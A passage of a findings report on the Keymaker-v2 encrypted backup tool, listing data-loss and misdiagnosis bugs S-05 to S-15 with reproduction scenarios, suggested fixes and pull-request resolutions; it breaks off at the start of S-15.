
### S-05

**Switching Text to Seed phrase rewrites the typed secret irreversibly and the rewritten text is what gets sealed**

- Kind. bug
- Severity. medium / low
- Status. Partly recorded. Fixed in pull request [#346](https://github.com/404SecNotFound/Keymaker-v2/pull/346), merged into `main`.
- Location. `src/components/encryptor/use-encryptor-state.ts:1750`
- Demonstrated by running code. yes
- Reported by 2 finder(s), checked by 4 verifier(s). All verdicts were "confirmed".

**What is wrong**

handleInputTypeChange('seed') converts whatever is in textSecret into grid cells with seedWordsFromText and then overwrites textSecret with the cleaned words. seedWordsFromText (src/components/seed-grid.tsx:88-91) NFKD-normalises, lowercases, deletes every non a-z character, drops tokens that become empty and keeps only the first 24 words. The original text is not kept anywhere, and leaving seed mode does nothing to restore it ('Leaving seed mode needs nothing'). The seed-mode seal is gated by seedIncomplete, but Text mode is not: once the user clicks back to Text, the Encrypt button seals the rewritten string. The same rewrite is reached from openDoor('seed') / the command bar 'Start' door when already on Encrypt, and from File mode, where it is applied to a textSecret left over from an earlier visit to Text mode (handleInputTypeChange never clears textSecret on a type switch).

**How it plays out**

On Encrypt, Text mode, the user types a non-seed secret, e.g. 'Vault PIN 4471, Safe combo 12-34-56 Upper'. They click the 'Seed phrase' pill (curiosity or a mis-click), see a grid, and click 'Text' again. textSecret is now 'vault pin safe combo upper'. The textarea is blurred by default (showTextSecret is false), so the change is not visible unless they reveal it. They press Encrypt: the container authenticates and the receipt reports success, but it holds a secret with digits, punctuation and case removed (and anything past 24 words dropped). The loss is found only at recovery time.

**Suggested fix**

Keep the pre-clean text (a ref or state wiped with the other secrets) when entering seed mode and restore it on leaving if the grid was not edited; or refuse/confirm the switch when the text is not seed-shaped (any token that cleans to something different from itself, or more than 24 tokens). Never overwrite textSecret with a lossy transform without the user seeing the result.

**Prior record**

Partly recorded: docs/reports/REVIEW-2026-10-22.md item 8 (line 85) proposes "keep the pre-clean text in a ref across the Text-to-Seed rewrite" as part of a different finding (same-type pill click); that fix has not landed. The lossy truncation/stripping itself is not recorded as its own finding in SECURITY-AUDIT.md, docs/ROADMAP.md or docs/reports.

**Resolution**

Fixed in pull request [#346](https://github.com/404SecNotFound/Keymaker-v2/pull/346) (branch `claude/s-05-text-to-seed-rewrite`, head commit `1c9b7f7`). The pull request is merged into `main`, and all 15 CI checks passed on its head commit before merging. The head commit is a merge of `main` into the branch that resolved a conflict in `CHANGELOG.md`. Entering Seed phrase from Text still cleans the text into the grid and writes the cleaned words to the secret, so the cells and the sealed bytes agree. When the cleaning changed the text, `handleInputTypeChange` in `src/components/encryptor/use-encryptor-state.ts` now also keeps the typed text and the cleaned string it wrote. Leaving Seed phrase, to Text or to File, puts the typed text back if the secret still equals the cleaned string, and the held copy is always cleared on leaving, so it cannot overwrite a later secret. Pressing a phrase length and pressing it back, or changing a word and changing it back, gives the typed text back, because the test is on the secret and not on whether the grid was touched. The held text is cleared by Wipe now, the lock and a seal, and it arms the lock timer and the Wipe now button, because a secret of digits and punctuation cleans to no words. What is not changed. What seed mode seals is still the grid's words, so a backup sealed while Seed phrase is selected still holds the cleaned text. A word changed to a different word keeps the grid's words, and the typed text is not restored. The other option in the suggested fix, a refusal or a confirmation when the text is not seed-shaped, is not implemented, and the switch still shows no warning. `tests/browser/seed-text-restore.spec.ts` covers the round trip by value and by sealed bytes, text past 24 tokens, an edited grid, File, an empty box, a sealed secret not coming back and the wipe. The commit messages report that each guard was shown to fail with its line removed and the round-trip tests with the change reverted. Not verified. The pull request reports that typecheck, release-notes, recovery, a plain build and the Chromium browser run passed locally before `main` moved, and says CI covers the current base. Beyond the scan's own run, no source says the finding was reproduced on unmodified `main` before the fix.

### S-06

**Clicking an input pill, including the one already selected, destroys an unsaved Text-mode backup or cancels a running job**

- Kind. bug
- Severity. medium / low
- Status. Recorded before. Fixed in pull request [#347](https://github.com/404SecNotFound/Keymaker-v2/pull/347) and pull request [#352](https://github.com/404SecNotFound/Keymaker-v2/pull/352), both merged into `main`.
- Location. `src/components/encryptor/use-encryptor-state.ts:1719`
- Demonstrated by running code. no, code reading only
- Reported by 3 finder(s), checked by 5 verifier(s). All verdicts were "confirmed".

**What is wrong**

After a Text-mode or Seed-mode seal, processData clears the plaintext (`setTextSecret('')` and the seed cells, lines 2788-2790) and the password (finishOperation). From then on the container in `outputText` / `created.armored` is the page's only copy of the backup until the user copies, downloads or prints it.

`handleInputTypeChange` (1719-1776) has no same-type early return and no check for an unsaved backup. It unconditionally runs `setOutputText('')` (1756) and, when `formModeRef.current === "encrypt"`, `setSealedPeek(null); setReceipt(null); setCreated(null); dispatchWorkflow({type:"cleared"})` (1766-1771).

The pills in secret-form.tsx:214 and :223 call it directly, are never disabled, and do not skip the already-pressed case. Only the Seed pill (:240) has that guard. So one click on File, or on the already-highlighted Text pill, erases the container with no confirmation and no undo.

Every other non-explicit path was deliberately fixed to keep this container: the idle lock (`keepingContainer`, 1601-1611), a tab change (`keepingBackup`, 1474-1475, restored at 1692-1696), and the cross-tab update reload (`holdsUnsaved`, 3754). ROADMAP section 06e records "an input switch on the Encrypt tab" clearing the backup as intended, but a click on the already-selected pill is not a switch, and for a real switch nothing warns that the only copy is about to go.

Same root cause, second effect: because there is no same-type guard, clicking the already-selected pill during a running operation bumps `opSeqRef` and calls `cancelAllCryptoWork()` (1726-1728), silently aborting the encrypt or unlock.

**How it plays out**

1. Encrypt tab, Text mode: type a note or seed phrase that exists nowhere else, set a password, press Encrypt.
2. The receipt and the keym2: container appear. The text box and password are now empty.
3. Before copying or downloading, click "Text" (already selected) or "File".
4. Output box, receipt and `created` are cleared. Plaintext and ciphertext are both gone.

If recovery shares were issued and transcribed, they now open nothing. No attacker is needed; this is accidental loss in a default flow.

**Suggested fix**

Make `handleInputTypeChange` a no-op when the requested type equals the current one (including seed vs text). When `created.armored` is non-empty and no export has started (the `holdsUnsaved` condition), either keep the container across the switch as a tab change does, or ask for confirmation first. Add a test with a negative control that clicks each pill after a Text-mode seal.

**Prior record**

docs/ROADMAP.md:1366-1369 (section 9.6, part e) records "An input switch on the Encrypt tab and a new encrypt also clear it" as intended; mirrored in use-encryptor-state.ts:755 and 1763-1765. The same-pill click (no actual switch) and the cancel of a running operation by that click are not recorded there.

**Resolution**

Fixed in two pull requests, both merged into `main`. Pull request [#347](https://github.com/404SecNotFound/Keymaker-v2/pull/347) closed the press on a pill that is already selected and the inheritance path. Pull request [#352](https://github.com/404SecNotFound/Keymaker-v2/pull/352) closed the switch to a different pill.

Pull request [#347](https://github.com/404SecNotFound/Keymaker-v2/pull/347) (branch `claude/s-06-input-pill-click`, head commit `6648c02`). The pull request is merged into `main`, and all 15 CI checks passed on its head commit before merging. It was opened stacked on the S-05 branch, so that it showed only its own diff, and was retargeted to `main` before merging. The head commit merges the S-05 branch and `main` into it and resolved a conflict in `CHANGELOG.md`. What it closed. The File and Text pills in `src/components/encryptor/secret-form.tsx` now do nothing when they are already pressed, and the Seed phrase pill already had that guard. A press on the selected pill no longer ends a running seal or decrypt, empties the output box, or on Encrypt clears the receipt and the created backup, and on Decrypt it no longer clears the decrypted text. Text pressed over the Seed phrase grid is still a switch, because the Text pill is not selected there. `openInheritance` in `use-encryptor-state.ts` also called the input handler when the form was already landing on Encrypt with Text. It now works out the input the form lands on first and calls the handler only when that is not Text. So setting up an inheritance from the Tools tab, the command bar or Decrypt no longer erases the backup just made or stops a running seal. The guard sits on the pills and not in `handleInputTypeChange`, because the door and inheritance callers call the handler straight after a mode change, when its closure still holds the previous mode's input type. What it left open. A switch to a different input pill was unchanged by it. That switch still ended a running job and, on Encrypt, emptied the output box and cleared the receipt and the created backup, with no confirmation, and after a Text or Seed phrase seal that container is the page's only copy. The pull request recorded this as intended in `docs/ROADMAP.md` section 9.6 part e and left it for a decision. Pull request [#352](https://github.com/404SecNotFound/Keymaker-v2/pull/352) is that decision. `tests/browser/input-pill-click.spec.ts` covers the selected Text, File and Seed phrase pills after a seal, the Text pill on Decrypt and during a seal, a real switch still switching, and the inheritance paths from Tools, the command bar and Decrypt. Two of its tests skip outside Chromium. The commit messages report that each pill's guard was shown to fail with its line removed, that with the change reverted the tests for Text after a seal, File, Decrypt and a press during a seal fail, and that the Seed phrase test passes either way because that pill already had its guard.

Pull request [#352](https://github.com/404SecNotFound/Keymaker-v2/pull/352), "Ask before an input switch discards a backup that was not exported (S-06)" (branch `claude/s-06-confirm-input-switch`, head commit `2e8cea3`, merge commit `afde44b`). The pull request is merged into `main`, and all 15 CI checks passed on its head commit before merging. What is closed. A switch to a different input on the Encrypt tab now asks before it discards a backup that has not been exported. The Text, File and Seed phrase pills in `secret-form.tsx` call a new `requestInputTypeChange` in `use-encryptor-state.ts` instead of `handleInputTypeChange`, and the same-pill guard from [#347](https://github.com/404SecNotFound/Keymaker-v2/pull/347) is kept in front of it. The seed phrase and file doors ask too. `openDoor` now asks first and the former body of `openDoor` is `runDoor`, so a Keep leaves the page, the Workspace page included, where it was. The question is a new alert dialog in `src/components/encryptor/input-switch-dialog.tsx`, mounted in `encryptor-tool.tsx`. It says the backup has not been downloaded or printed from this page and that it may be the only copy. Focus starts on "Keep the backup", and Escape, a click outside and Close all keep it, with the container, the receipt and the selected pill as they were. "Switch and lose it" runs the switch that was asked for, with the same discards as before. Focus goes back to the control that was pressed, or to the pill now pressed when the pressed control was a door on the Workspace page that the switch unmounts. A backup counts as exported when the workflow's ledger of exports has an entry for it, which is a download started, a paper vault sent to print or a streamed save. That test is now one constant, `unexportedBackup`, and the cross-tab update guard (`holdsUnsaved`) reads the same constant, so there is one definition. The question is asked only on the Encrypt tab, with a backup on screen and an empty ledger. A question left open closes and answers nothing if the backup stops being unexported, for example after a wipe. The idle lock keeps an unsaved Text backup, so the question stays open across a lock. What is not changed. Copy, the QR picture and the self-extracting page are not in the ledger, so the question is still asked after them. The pull request calls this ledger behaviour that is unchanged and open for an owner decision. A new seal over an unexported backup still replaces it with no question, and `docs/ROADMAP.md` section 9.6 part e records that as intended. A File seal leaves nothing on screen, a running seal has no backup yet, and a different pill on Decrypt still clears the decrypted text, and none of these ask. `handleInputTypeChange` itself is not guarded, for the reason given for [#347](https://github.com/404SecNotFound/Keymaker-v2/pull/347). The dialog text is hard-coded to this one question. `docs/ROADMAP.md` section 9.6 part e and `CHANGELOG.md` describe the change. `tests/browser/input-switch-confirm.spec.ts` covers every pill after a Text and a Seed phrase seal (ask, keep, escape, switch), a click outside and the corner Close, the doors including the command bar and the Workspace page, each export path, copy, the QR picture and the self-extracting page still asking, the cases that must not ask, focus, the idle lock and an axe scan of the open dialog. Its test for a seal still running skips outside Chromium. `tests/browser/seed-text-restore.spec.ts` was edited to answer the question where it switches after a seal. The pull request reports that the new spec fails 35 of its 48 tests against a build of `main`, and that the 13 that pass are the cases that do not ask. It reports that the implementer removed 20 guards one at a time and 19 made a test fail, and that an independent review did the same for 13 and 12 made a test fail. The one that did not bite in either set is the streamed save not being recorded. The pull request explains that a save exists only for File seals, which leave nothing on screen, so it cannot change this question. Three follow-up changes from review (focus after a door on the Workspace page, the label while the dialog closes, and the lock) each have a test that the commit message reports failing with its fix removed. Not verified. For [#347](https://github.com/404SecNotFound/Keymaker-v2/pull/347), the pull request reports that typecheck, release-notes, recovery, a plain build and the Chromium browser run passed locally before `main` moved, and says CI covers the current base. For [#352](https://github.com/404SecNotFound/Keymaker-v2/pull/352), the browser run was Chromium only, and Firefox and WebKit were left to CI. The pull request reports that typecheck, release-notes, recovery and a plain build exit 0 and that the full Chromium suite at `--workers=2` on the final commit gave 606 passed, 5 skipped and 2 failed. Of the two failures, it reports that `verify-recovery-lock.spec.ts:118` passes 3 of 3 alone and failed under machine load, and that `keyfile-gate.spec.ts:414` fails the same way on a local build of `main` while CI on `main` is green. It says neither is caused by this change. The scan marked this finding as code reading only, and the only run against unmodified `main` that the pull request reports is the new spec failing 35 of 48 tests.

### S-07

**keym2.py with --out equal to --in can truncate the only container or replace it with plaintext**

- Kind. bug
- Severity. medium / low
- Status. Recorded before. Fixed in pull request [#335](https://github.com/404SecNotFound/Keymaker-v2/pull/335), merged into `main`.
- Location. `reference/keym2.py:6610`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 2 verifier(s). All verdicts were "confirmed".

**What is wrong**

No command compares --out with --in. open_private truncates the target in place (`os.ftruncate(fd, 0)`) and the callers then write non-atomically (add-shares at 7185, add-passkey at 7212, decrypt/encrypt at 7328). If --out names the input, the original bytes are gone as soon as truncation happens; any write failure after that leaves a truncated file. For `decrypt`, a successful run replaces the container with its plaintext. The internal-error message at 7368 ("every command here reads its input and writes somewhere else") is false in this case.

**How it plays out**

(1) Owner enrols shares in place: `add-shares --in backup.keym --out backup.keym` on a full disk or under a quota. The write fails part-way and the only container is now a fragment that no secret opens. (2) Heir runs `decrypt --in backup.keym --out backup.keym`: exit 0, the encrypted backup no longer exists and the file under the backup's name is the bare secret.

**Suggested fix**

Refuse when --out resolves to the same file as --in (os.path.samefile, or compare st_dev/st_ino after open and before truncation). Independently, write to a 0600 temporary file in the target directory and os.replace it into place, so a failed write never leaves a truncated target.

**Prior record**

docs/reports/REVIEW-2026-11-10.md:65 ("`--out` equal to `--in` can destroy the only container. Reviewer-confirmed. `add-shares` left a 3169-byte container at 1024 bytes.") Still unfixed in the current tree; the decrypt-replaces-container-with-plaintext variant is the same root cause and is not called out separately there.

**Resolution**

Fixed in pull request [#335](https://github.com/404SecNotFound/Keymaker-v2/pull/335) (branch `claude/s-07-keym2-out-equals-in`, head commit `efd0412`). The pull request is merged into `main`, and all 15 CI checks passed on its head commit before merging. The fix covers `reference/keym2.py` and the v1 tool `reference/keym.py`. An `--out` that is the same file as any input is refused before anything is written. The comparison is by device and inode, so relative and absolute paths, symlinks, hard links, `/proc/self/fd/N`, `/dev/fd/N` and bind mounts are all caught. The key file and the shares file count as inputs, and standard input, standard output and standard error are protected in the same way. So `decrypt --in X --out X` no longer replaces the container with its plaintext. Output is now written to a private temporary file named `.keym-<12 hex>.tmp` in the target's directory (mode 0600, created with `O_EXCL` and `O_NOFOLLOW`, then fsynced) and renamed into place, so an existing file at `--out` is never left half-written. The scripts install no signal handlers, and signal behaviour is the same as before. `README.md`, `docs/RECOVERY.md` and `CHANGELOG.md` describe the refusal, the atomic write and the limits. The pull request reports five independent reviews. The last could not damage an input or leave a partial target across 320 `kill -9` runs, 300 race attempts and every same-file spelling tried, where `main` left a partial target 18 times in the same runs. Each part of the fix was shown to fail self-test checks in both tools when removed. Known limits that remain. A kill (SIGTERM, SIGHUP, SIGKILL, power loss) or a second Ctrl-C during cleanup can leave one `.keym-*.tmp` file, mode 0600, that may hold plaintext, and the documents say to delete it. A pipe from the same file (`cat X | keym2.py decrypt --out X`) is not detected, because a pipe carries no file name to compare. A hard-linked or symlinked `--out` is replaced by a new 0600 file and is not written through. Not verified. No local run of the full browser suite exited 0. Four runs each ended with one or two failures out of about 450, a different test every time, and each of those tests passed when its spec was rerun. The pull request changes no file under `src`, `tests`, `public` or `scripts`, and says CI is the browser gate.

### S-08

**Argon2id memory-allocation failure is reported as a wrong password in the app, keym2.py and the v1 path**

- Kind. bug
- Severity. medium / low
- Status. Recorded before. Fixed in pull request [#337](https://github.com/404SecNotFound/Keymaker-v2/pull/337), merged into `main`.
- Location. `src/lib/keym-v2.ts:1473`
- Demonstrated by running code. yes
- Reported by 4 finder(s), checked by 7 verifier(s). All verdicts were "confirmed".

**What is wrong**

In unwrapCandidates, any exception from deriveSlotKeyFor that is not a KeymakerError makes the walk skip the slot (`continue`). Only a failure to load hash-wasm is typed (loadHashWasm -> dependencyUnavailable). A failure to allocate the Argon2id memory inside hash-wasm (up to 256 MiB, the section 6 ceiling the app can itself write) surfaces as a plain RangeError or WebAssembly error, so it is treated the same as a slot with illegal parameters. On a single-slot container the walk then exhausts, openKeym2Stream reaches `if (chosen === null) reject()` (line 2971), and the caller receives the generic 'Decryption failed.' message, which decryptData and openContainerStream present as a wrong password or corrupt file. The code comment at lines 1459-1466 acknowledges the case ('a legal mem=262144 slot on a device that cannot allocate it') and deliberately skips. The KeymakerErrorCode union in keymaker-crypto.ts has no memory-unavailable code, so the fix proposed in the October review has not landed. The Python reference has the same behaviour: unwrap_master_key_from_slot catches `except Exception: return None` (reference/keym2.py line 1224).

**How it plays out**

The owner writes a backup on a desktop with Argon2id at 256 MiB (allowed by KDF_LIMITS.argon2id.maxMemoryKiB). Later the owner or an heir tries to open it on a phone or a memory-constrained tab where the WebAssembly memory cannot grow to 256 MiB. The correct password is rejected with the same message as a wrong one. Nothing tells them the device is the problem, so they may conclude the password is lost or the backup is corrupt, when it would open on another machine or with keym2.py.

**Suggested fix**

In the catch, tell hash-wasm's parameter refusal (message begins 'Memory size should be') apart from an allocation failure (RangeError, or WebAssembly memory errors). For an allocation failure, remember it and, if the walk ends with no slot opened, throw a typed KeymakerError (for example 'kdf-memory-unavailable') that names the slot's memoryKiB and says to try a device with more memory. Keep the walk going first so another slot can still open the container. Catch MemoryError separately in keym2.py. Add a test that stubs the Argon2id call to throw RangeError and asserts the typed code, with a negative control.

**Prior record**

docs/reports/REVIEW-2026-10-22.md:65 (item 2.4, with proposed fix: typed KeymakerError "kdf-memory-unavailable") and docs/reports/REVIEW-2026-11-10.md:63 ("An Argon2id allocation failure is reported as a wrong password in both languages (October 2.4). Reviewer-confirmed."). Note REVIEW-2026-10-22.md:530 lists it as a planned outcome ("no longer reported as a wrong password"), but the current code still has no such typed code, so it remains open.

**Resolution**

Fixed in pull request [#337](https://github.com/404SecNotFound/Keymaker-v2/pull/337) (branch `claude/s-08-kdf-memory-unavailable`, head commit `b7d7072`). The pull request is merged into `main`, and all 15 CI checks passed on its head commit before merging. Pull request [#336](https://github.com/404SecNotFound/Keymaker-v2/pull/336) carried the same commits but was merged into the S-07 branch and not into `main`, so [#337](https://github.com/404SecNotFound/Keymaker-v2/pull/337) is the one that landed the change. The head commit is the same in both, and its checks ran twice with every run passing. `docs/FORMAT-V2-DESIGN.md` gains section 6.2, which defines the resource failure class. A slot that cannot be derived is skipped and the walk continues. The resource report is given only if no slot unwrapped, so a container with another way in still opens. In TypeScript, `src/lib/keymaker-crypto.ts` raises a typed `kdf-memory-unavailable` error from the one place Argon2id runs, and `src/lib/keym-v2.ts` applies the slot walk and the precedence. The wording differs for reading, for writing, for a writer with no memory setting (the Audio tab) and for a v1 container with a single password. In Python, `keym2.py` and `keym.py` exit with status 3 and a message that names the memory needed, and `--help` lists the status. A failure for lack of threads is in the same class. New tests are `npm run test:kdf-memory` (112 checks), 32 parity checks in `reference/crosstest2.py` and `tests/browser/kdf-memory.spec.ts`. The pull request reports about 7,000 process runs under real limits in both languages, with a right password never reported as wrong, a wrong password never opening anything, and PBKDF2 never producing the memory message. Negative controls were shown to bite for the classifier, the reader's gate, the precedence, the stop rule and each wording. Known limits that remain. Anyone who can edit a container can raise `memory_kib` so that the resource message shows for any password, which section 6.2 allows and which stays literally true. On a streamed encrypt a save dialog may already have created an empty file before the failure. Not verified. Firefox and WebKit were not available locally, and the new browser spec skips at describe level for them. The Audio tab's message is tested in its pure helper and by a source check of the tab's catch, and was not exercised in a browser. Real phones and 32-bit browsers were not verified.

### S-09

**Service worker does not fall back to the cached app when the host answers with an HTTP error**

- Kind. bug
- Severity. low
- Status. New
- Location. `public/sw.js:265`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 2 verifier(s). All verdicts were "confirmed".

**What is wrong**

The navigation branch is `fetch(event.request).catch(() => ownMatch(event.request).then((cached) => cached || ownMatch(`${BASE}/`)))`. `fetch` rejects only on a network failure. A 404, 500 or 503 resolves normally and is returned to the browser as-is, so the precached shell is never consulted. Every top-level load is a navigation (`event.request.mode === 'navigate'`), and so are the recovery-kit links in recovery-kit-dialog.tsx (`/recovery/keym2.py`, `keym.py`, `RECOVERY.md`, `requirements.txt`), so they take the same branch even though all are precached. The comments at sw.js:46-50 say the kit is precached because 'the moment someone needs these is the moment the website is unreachable'; that holds only when unreachable means no connectivity.

**How it plays out**

The Pages site is unpublished, the repo is renamed or made private, the account is suspended, or GitHub Pages has an outage returning 5xx. A user with the app installed and fully cached opens it while online and gets GitHub's 404 or error page instead of the cached app; clicking a recovery-kit download gives the same error page. The only way through is to cut the network (airplane mode), which a person trying to recover a backup has no reason to guess. Nobody can attack with this; it is an availability failure of the offline guarantee in exactly the case it exists for.

**Suggested fix**

In the navigation branch, treat a non-OK response as a miss when this worker's cache holds the URL: `fetch(req).then(r => r.ok ? r : ownMatch(req).then(c => c || (isShellPath ? ownMatch(`${BASE}/`) : r)))`, keeping the existing `.catch`. Restrict the shell fallback to the app's own routes so a genuine 404 for an unknown file still shows. Add a browser test that routes the document request to a 503 and expects the app to render.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-10

**Backup checklist marks the recovery test done after a passkey-only verify, leaving the password untested**

- Kind. bug
- Severity. low
- Status. New
- Location. `src/lib/backup-workflow.ts:354`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 2 verifier(s). All verdicts were "confirmed".

**What is wrong**

deriveSteps() marks the 'recovery' step ('Test a way back in') as done for ANY entry in workflow.verified, including one whose how is 'passkey'. The entry is dispatched in use-encryptor-state.ts:3145-3149 whenever a verify opens bytes whose SHA-256 matches the backup just created, with how = verified.openedBy; when the user verifies with 'Use a passkey' and an empty password field (the password is cleared after a successful encrypt), openedBy is 'passkey'. If the verified bytes came from a file, the 'saved-copy' step is also completed with '...opened with the passkey' (line 325-331). recovery-tab.tsx:66 likewise shows 'Recovery test: Verified with the passkey'. FORMAT-V2-DESIGN §4.7 states the passkey slot is 'convenience, never the backup of record', 'The other slot is the backup', and 'The UI must not present a passkey as protection' because the credential is bound to the hosting origin and one authenticator. The encrypt form has no password confirmation field, so the passphrase slot is never exercised unless the user verifies with the password.

**How it plays out**

User encrypts a seed phrase with 'Passkey quick access' on and mistypes (or later misremembers) the password. They load the saved file on the Decrypt tab, press 'Use a passkey', tick verify-only and tap. The checklist shows saved-copy and recovery both done, every step green. Later the authenticator is lost/wiped, or the app moves origin (custom domain, mirror, offline copy), and the only remaining slot is a passphrase nobody ever confirmed opens the file: the secret is permanently lost while the tool reported the backup as tested.

**Suggested fix**

Do not let a 'passkey' verify satisfy the recovery step (or the recovery half of saved-copy). Keep it as a recorded fact ('the passkey opens it') but leave the step todo/started with wording such as 'The passkey is quick access, not the backup: verify with the password (or the shares) as well.' Add a backup-workflow-test case for a passkey-only verified list.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-11

**Editing "Shares to print" silently lowers the threshold to 2**

- Kind. bug
- Severity. low
- Status. New
- Location. `src/components/encryptor/secret-form.tsx:1279`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 2 verifier(s). All verdicts were "confirmed".

**What is wrong**

The share-count input clamps on every keystroke and then clamps the threshold down to the transient count: `const n = Math.round(Number(e.target.value)); if (!Number.isFinite(n)) return; const next = Math.min(Math.max(n, 2), 8); setShamirCount(next); setShamirThreshold((t) => Math.min(t, next));` (lines 1272-1279). An empty field is `Number("") === 0`, which is finite, so clearing the field (Backspace, or select-and-delete before typing the new number) sets the count to 2 and the threshold to min(t, 2) = 2. When the user then types the intended count, the count goes back up but the threshold is never restored. The same happens for any transient value below the current threshold (e.g. typing "1" on the way to a larger number). The threshold change happens in a different field from the one being edited and is not announced; only the neighbouring number box and the summary sentence show it. The threshold field has the mirror problem on itself (clearing it snaps to 2; typing "4" after that yields "24" clamped to the count, i.e. k = n), but that one is at least visible in the field being typed in.

**How it plays out**

User picks the 3-of-5 preset (no two holders can open it together), then changes the count to 7: clicks the field, presses Backspace, types 7. Backspace makes the state count=2, threshold=2; the field now shows "2", typing 7 gives "27" clamped to 8; the user corrects it to 7. Result: a 2-of-7 set instead of the intended 3-of-7, any two strip holders can now open the backup without the password, the exact property the user chose 3 to prevent, unless they notice the other box changed. Shares are issued once and cannot be reissued.

**Suggested fix**

Keep the raw text of both number fields in local state and commit/clamp on blur (or Enter), ignoring the empty string instead of treating it as 0. Never lower the threshold as a side effect of a transient count; if a committed count is below the threshold, say so visibly (or refuse) rather than silently reducing k. Add a Playwright test that types with real key events (Backspace then digits) and asserts the threshold is unchanged.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-12

**Wipe during the commit of a streamed encrypt leaves a saved file whose recovery shares were never shown**

- Kind. bug
- Severity. low
- Status. New
- Location. `src/components/encryptor/use-encryptor-state.ts:2675`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

In the streamed (over 100 MB) encrypt path the file is committed with `await saveTo.commit()` and only afterwards are the shares put on screen. Stop, mode switches, input switches and doors are all held off by committingRef during the commit, and the Stop button is hidden (secret-form.tsx:2027) with the stated reason that stopping then 'could only lose the shares it was written with'. But clearSensitiveState has no committingRef check and the 'Wipe now' button (secret-form.tsx:2084-2093) and command-bar entry stay live. A wipe during the commit bumps opSeqRef; the commit still resolves, the post-commit `if (isStale()) return;` drops streamed.shares, and the finally block leaves the committed file in place because target.state is 'committed'. The page then shows only the generic 'Wiped' acknowledgement.

**How it plays out**

User encrypts a large file with recovery shares and 'The strips need the password too' (§4.8: one slot that needs both). While the page shows 'Finishing the save' (Chromium's close() of a large writable can take seconds), they press Wipe now. The .keym file exists at the chosen name at full size, but the strips needed to open it were never displayed and cannot be reissued: the file is permanently unopenable, and nothing on screen says so. Without §4.8 the password still opens it, but the heir path the owner configured silently does not exist.

**Suggested fix**

Either defer a wipe requested during the commit until the commit settles and then tell the user the file was saved but its shares were discarded (naming the file as unusable when the policy is password-and-shares), or hide/disable Wipe for the commit moment as Stop already is. At minimum, when a stale post-commit return drops streamed.shares, surface a persistent notice that the saved file's shares were lost.

**Prior record**

Not searched in docs/ROADMAP.md or prior audit documents. The only related record found is the in-code comment at src/components/encryptor/use-encryptor-state.ts:2673-2674, which acknowledges a wipe during commit but not the unopenable-file consequence.

### S-13

**keym2.py add-passkey without --salt writes a slot no authenticator can open and reports success**

- Kind. bug
- Severity. low
- Status. New
- Location. `reference/keym2.py:7200`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

The CLI requires --prf-output and treats --salt as optional ("conformance testing only", line 6993). When --salt is absent, build_passkey_slot draws the slot salt itself (lines 1801-1802) after the PRF output already exists. A PRF output is a function of derive_prf_salt(slot_salt), so the supplied output cannot correspond to the salt that ends up in the slot. The slot is wrapped under a key the real authenticator will never reproduce, and the command prints "A passkey slot was added." with exit code 0.

**How it plays out**

Someone enrols a passkey from the command line following the help text ("32-byte hex WebAuthn PRF output for this slot's derived salt"). The container now shows a passkey slot in inspect and in the app, but tapping the key always fails. The password slot is unaffected, so nothing is lost; the user is misled into believing a second way in exists, and the dead slot becomes salts[0] for the app's passkey unlock (see the finding above).

**Suggested fix**

Make --salt required for add-passkey (the user must run prf-salt on it first), or have the command draw the salt, print the derived PRF salt and read the PRF output afterwards.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-14

**File mode treats a text file of bare base64 as a raw legacy container and reports a wrong password**

- Kind. bug
- Severity. low
- Status. New
- Location. `src/components/encryptor/shared.ts:721`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

containerFromTextFile() recognises a text file only by a prefix: 'keym2:', 'KEYM1:', a self-extract page, paper parts, or share text. Anything else returns null (line 721) and use-encryptor-state.ts:2820-2823 hands the file's raw bytes to the reader. A .txt holding bare base64 is therefore passed as-is to decryptData -> detectFormat (keymaker-crypto.ts:1303-1339), which finds no KEYM/IBTZ magic in the ASCII text and returns 'ibtz-v0'. legacyDecryptFile then takes the first 16 characters as salt and the next 12 as IV, runs 1,000,000 PBKDF2 iterations (up to five times for a non-ASCII password via legacyDecryptWithNormalizationFallback), fails the GCM tag, and the UI shows 'The password or key file may be incorrect'. The paste box opens the same text: use-encryptor-state.ts:2847-2851 base64-decodes unprefixed input, and shared.ts:628 states 'Decryption still accepts bare base64 IBTZ blobs'. reference/keym.py also accepts bare base64 (reproduced for a KEYM v1 container). The function's own doc comment (shared.ts:652-657) describes this exact failure for the other text forms and says it was fixed; bare base64 is the one form left out.

**How it plays out**

Someone who saved an IttyBitz-era encrypted text blob (which had no prefix) into a .txt file, or an heir handed that file, chooses it under Decrypt > File with the correct password. The app spends a KDF run and says the password may be wrong. Nothing tells them to paste the contents into the text box instead, so a correct password is retyped or the backup is assumed dead. No attacker involved; this is a recoverability and misdiagnosis bug. Not reproduced in a browser.

**Suggested fix**

In containerFromTextFile, after the prefixed forms, try the whole trimmed text as base64 when it consists only of base64 characters and whitespace; if the decoded bytes start with the KEYM or IBTZ magic return them, and if they do not but decode cleanly and are at least 29 bytes, return them as a v0 candidate (the same thing the text box does). Add a file-mode test with an unprefixed IBTZ v1 blob and a negative control.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-15

**Paper-part text over 64 KiB is refused before the reassembler runs, so large paper backups cannot be pasted or scanned back**

- Kind. bug
- Severity. low
- Status. New
- Location. `src/components/encryptor/use-encryptor-state.ts:1117`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

